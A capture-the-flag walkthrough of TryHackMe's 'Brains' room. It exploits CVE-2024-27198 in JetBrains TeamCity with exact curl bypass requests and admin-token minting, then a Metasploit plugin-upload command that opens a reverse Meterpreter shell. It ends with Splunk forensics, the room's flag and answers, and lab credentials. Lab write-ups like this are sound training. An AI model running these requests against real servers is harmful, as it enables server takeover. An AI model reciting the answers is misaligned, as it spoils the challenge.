# TryHackMe: Brains — Walkthrough

> *"The city forgot to close its gate."*

**Room:** Brains (TryHackMe Hackathon)
**Difficulty:** Easy
**Attack box:** WSL Kali Linux over the THM VPN
**Targets:** `10.144.156.104` (red side) · `10.145.185.184:8000` (Splunk, blue side)

The room has two halves. In the first, I broke into a server and read `flag.txt`. In the second, I acted as a forensics analyst and used Splunk to trace what an attacker did after compromising the same kind of server.

---

## Part 1 — Red: Getting In

### 1. Recon

I started with a full TCP port scan, with default scripts and version detection:

```bash
nmap -sC -sV -p- --min-rate 2000 -oN brains_nmap.txt 10.144.156.104
```

```
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11
80/tcp    open  http    Apache httpd 2.4.41 ((Ubuntu))   — title: Maintenance
50000/tcp open  http    Apache Tomcat                    — title: TeamCity Maintenance — TeamCity
```

Port 80 was only a "Maintenance" placeholder. Port 50000 stood out: JetBrains TeamCity, a CI/CD server. TeamCity has had several serious unauthenticated bugs, so I made it the main target.

### 2. Fingerprinting TeamCity (and waiting on it)

My first try was to pull a version string from the login page:

```bash
curl -s http://10.144.156.104:50000/login.html | grep -io 'version[^<]*' | head
```

That returned nothing, so I looked at the raw root page:

```bash
curl -sL http://10.144.156.104:50000/ | head -40
```

The HTML comment at the top explained it:

```
Page: maintenance-welcome
Stage: APPLICATION_STARTING
```

TeamCity was still booting, so there was no login page yet. The page still leaked something useful, though. Every static asset had a cache-busting suffix, `?v147512`, and **147512 is a build number. It maps to TeamCity 2023.11.3.** Versions before 2023.11.4 are vulnerable to **CVE-2024-27198**, an authentication bypass in TeamCity's web routing.

### 3. Confirming CVE-2024-27198

The bypass works because TeamCity mishandles a request to an unknown path (`/hax`) that carries a `jsp=` parameter ending in `;.jsp`. The request skips authentication and is routed to whatever path is inside the parameter. I tested it against the REST server-info endpoint:

```bash
curl -s "http://10.144.156.104:50000/hax?jsp=/app/rest/server;.jsp"
```

The first attempt returned nothing. A `curl -si` showed an **HTTP 503**: the server was still initializing. Instead of retrying by hand, I polled until the startup page went away:

```bash
while curl -s http://10.144.156.104:50000/ | grep -q 'APPLICATION_STARTING\|maintenance-welcome'; do echo "still starting..."; sleep 20; done; echo READY
```

Once it printed `READY`, the same bypass request returned full server XML without any credentials:

```xml
<server version="2023.11.3 (build 147512)" ... webUrl="http://brains.thm:50000">
```

This confirmed both the version and the bypass.

### 4. Minting an admin token

With unauthenticated REST access, I used the bypass to create an API token for user ID 1, the built-in administrator:

```bash
curl -s -X POST "http://10.144.156.104:50000/hax?jsp=/app/rest/users/id:1/tokens/pwn;.jsp"
```

```xml
<token name="pwn" ... value="eyJ0eXAiOiAiVENWMiJ9.V2M3djM4bDhaeW5f..."/>
```

From that point on I had a legitimate admin bearer token. I saved it to a shell variable as `$TOKEN`.

### 5. Dead end: the debug-processes route

The usual manual path from admin to RCE is to turn on TeamCity's hidden debug API. It lets an admin start an OS process. I wrote the enabling setting into `internal.properties`:

```bash
curl -s -H "Authorization: Bearer $TOKEN" -X POST \
  "http://10.144.156.104:50000/admin/dataDir.html?action=edit&fileName=config%2Finternal.properties&content=rest.debug.processes.enable=true"
```

Then I loaded the file in the Data Directory admin page to confirm it had saved. The page showed `rest.debug.processes.enable=true`. Next I tried to run `id`:

```bash
curl -s -H "Authorization: Bearer $TOKEN" -X POST \
  "http://10.144.156.104:50000/app/rest/debug/processes?exePath=id"
```

```
404 (Not Found) — com.sun.jersey.api.NotFoundException
```

I waited and retried twice in case TeamCity needed to reload its properties, and got the same 404 each time. The endpoint wasn't registered on this build, so I stopped putting time into this route.

### 6. RCE via malicious plugin upload (Metasploit)

An admin can also upload a **plugin**. A plugin is a zip of Java code that TeamCity loads and runs, so it's a direct path to code execution. Metasploit has a module that chains CVE-2024-27198 with a malicious plugin upload. I ran it in one shot, using my `tun0` address as the callback:

```bash
msfconsole -q -x "use exploit/multi/http/jetbrains_teamcity_rce_cve_2024_27198; \
  set RHOSTS 10.144.156.104; set RPORT 50000; \
  set LHOST $(ip -4 addr show tun0 | grep -oP '(?<=inet )[\d.]+'); \
  set LPORT 4444; run"
```

It returned a Meterpreter session. I dropped to a system shell to check who I was:

```
meterpreter > shell
id
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),27(sudo),118(lxd),...
```

### 7. User flag

```bash
cat /home/ubuntu/flag.txt
```

**Flag:** `THM{faa9bac345709b6620a6200b484c7594}`

---

## Part 2 — Blue: Finding the Attacker's Footprints in Splunk

The second half deployed a separate box (it came up at `10.145.185.184` for me). It runs Splunk with logs from a compromised Brains server. I logged in at `http://10.145.185.184:8000` with `splunk` / `analyst123`, opened **Search & Reporting**, and set the time picker to **All time**.

### Q1 — Backdoor user

User creation is written to `/var/log/auth.log` by `useradd`, so I searched for that:

```
index=* source="/var/log/auth.log" *useradd*
```

Most of the results were the normal `ubuntu` account being provisioned on Jul 2, plus a routine `fwupd-refresh` system account. One event stood out:

```
Jul  4 22:32:37 brains useradd[11207]: new user: name=eviluser, UID=1001, GID=1001,
  home=/home/eviluser, shell=/bin/bash, from=/dev/pts/0
```

This was an interactive (`/dev/pts/0`) creation of a login-capable account, created on the night of the compromise.

**Answer:** `eviluser`

### Q2 — Malicious-looking package

Package installs go to `/var/log/dpkg.log`. I narrowed the search to the attack date:

```
index=* source="/var/log/dpkg.log" "install " date_month=july date_mday=4
```

```
2024-07-04 22:58:25 install datacollector:amd64 <none> 1.0
```

This is a non-standard package with version `1.0` and no prior version (`<none>`). It was installed about 25 minutes after the backdoor user.

**Answer:** `datacollector`

### Q3 — Plugin installed after exploitation

TeamCity records admin actions in its own audit log, `teamcity-activities.log`. I searched it for plugin uploads:

```
index=* source="*teamcity*" "plugin" ("uploaded" OR ".zip") date_month=july date_mday=4
```

```
[2024-07-04 22:08:31,921] INFO - s.buildServer.ACTIVITIES.AUDIT - plugin_uploaded:
  Plugin "AyzzbuXY" was updated by "user with id=11" with comment
  "Plugin was uploaded to /home/ubuntu/.BuildServer/plugins/AyzzbuXY.zip"
```

The random 8-character name matches the automated plugin-upload technique I used in Part 1. The attacker came in the same way I did.

**Answer:** `AyzzbuXY.zip`

### Reconstructed attacker timeline (Jul 4, 2024)

| Time | Event | Source |
|---|---|---|
| 22:08:31 | Malicious plugin `AyzzbuXY.zip` uploaded to TeamCity, giving code execution as `ubuntu` | teamcity-activities.log |
| 22:32:37 | Backdoor account `eviluser` created with a bash shell | auth.log |
| 22:58:25 | Package `datacollector` 1.0 installed | dpkg.log |

---

## Answers

| Question | Answer |
|---|---|
| Content of flag.txt in the user's home folder | `THM{faa9bac345709b6620a6200b484c7594}` |
| Backdoor user created after exploitation | `eviluser` |
| Malicious-looking package installed | `datacollector` |
| Plugin installed after exploitation | `AyzzbuXY.zip` |

## Lessons

- **Build numbers leak versions.** The asset cache-buster `?v147512` gave away the exact TeamCity release before the app had even finished booting.
- **Be patient with slow services.** The 503s and empty responses came from TeamCity still starting, not from a failed exploit. A polling loop beat guessing.
- **Have a second route to RCE.** The debug-processes trick didn't exist on this build. Plugin upload is the more dependable admin-to-shell path in TeamCity.
- **Attack and detection mirror each other.** The same plugin-upload technique showed up in the defender's audit log, and an attacker's later moves (new user, new package) leave clean traces in `auth.log` and `dpkg.log`.
- **Fix:** upgrade TeamCity to 2023.11.4 or later, and don't expose port 50000 to untrusted networks.
